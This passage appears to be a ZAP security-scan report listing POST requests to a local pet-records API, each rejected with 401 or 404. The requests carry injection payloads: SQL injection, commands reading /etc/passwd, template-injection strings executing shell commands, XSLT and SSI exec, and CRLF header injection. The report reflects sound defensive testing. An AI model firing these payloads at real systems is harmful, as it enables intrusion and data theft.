  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any?\nSet-cookie: Tamper=3cd490c5-d672-4137-bf04-0f95365a1466")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any?\r\nSet-cookie: Tamper=3cd490c5-d672-4137-bf04-0f95365a1466")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any?\r\nSet-cookie: Tamper=3cd490c5-d672-4137-bf04-0f95365a1466\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any\nSet-cookie: Tamper=3cd490c5-d672-4137-bf04-0f95365a1466")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any\r\nSet-cookie: Tamper=3cd490c5-d672-4137-bf04-0f95365a1466")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("any\r\nSet-cookie: Tamper=3cd490c5-d672-4137-bf04-0f95365a1466\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("https://3274445843005029007%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("https://3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("https://3274445843005029007.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("https://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("nhdiQBapAaFotJtZpNQhIvcNKcHjSxPhhUVnwPHymjaUojCNxkHhZMuNsOdEsxqwswCnuRJYsbqvPCmcjCJGUVnGfYgSutkYrDXLilvUwVyrMIollykJGfHsfChnoEoXoRVfuQrrXoacqeLIeIhpkaWhIZNPgofZMlSRdLjandmBMqUTDTVyDvItiMImcBiqDNQwCMuhlGIkgeKKYdcmXusKFwmtdxkOTqeGKuouCQcpHTXmrAXYFKtpvAxanTDZJcairMCMoWvYWKncMnLAeQcqHKbAkvpeDGgNpIAtPQpAQXHvwsyqvngTOUDrXbFGrEsJKpsASwROLBquUGgiLwmAwRrfxdwfFCLwxEBQVtbDTmBAHLZBbwgxCeIMgKHNrCMvrYKwsxgjjoPLnheeOFxqQQwqYyNWBZRmAgnOVkJVKojlvPOdkYlWRwZLKUOeujNHvKBEYTDCxQxxyyarivhXqPdaVsnSHhFWahHkxoZaVkGYiwJAxrkMvViIAcP)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("response.write(786,082*832,593)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj 5082*2969 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj#set($x=9124*7488)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj#{4951*1337}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj${5037*6391}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj<%=4243*5794%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj<p th:text=\"${1577*1656}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{#7971*3725}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{4728*4501}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{@9595*4378}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{@math key=\"6256\" method=\"multiply\" operand=\"8780\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{{6618*1769}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{{67190|add:45930}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{{=8898*6233}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("zj{{print \"4938\" \"1419\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("5;URL='https://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("5;URL='https://3274445843005029007.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("EHQurdSswttrhBUkKofHnggihUgZcgStpEGBRQlAIxQRSlmgKdgoOhMQwvlkXySmTKyaKjEUXtZYESacQZgewEckxxLeKZkddpmXfuIrXZeewlgVLjxRDcrKlOEsOXcGcZPFeghFlvjREUtbmNyvbhLJkxAfGhFTcwMeyUFVaBPvQXdFMXBPlyRAZPstXkupQjAglYjnOXkZTlXNawfFfxxtZWPOEQJvRDhauvhDdkWCHnqVOHFATrwiHiwjCiVpwXdbBZudlPuhncpnakSSOKgdWwuUBFtpJxJCAyQZwJypJiOOeWkJSMabLFXiOFhBiiBmlAURfbCQuRIRNgLKZAtAXtiiIxUekdOlAjRpupVXClqlfYvBWmFQIMpFALcXLbtFEaqQWtbvDrlmCnOWkYlUjMQItUtFLWRHYyVIYiZKIMaodWewPjUmXOpjudosQQWMvcYWXCSwesFUjyntARWEDtausnWiUBuTsKsyNmxaeubEamanrELAvpmPAjH)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/weights
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/weights ()("John Doe'(")`
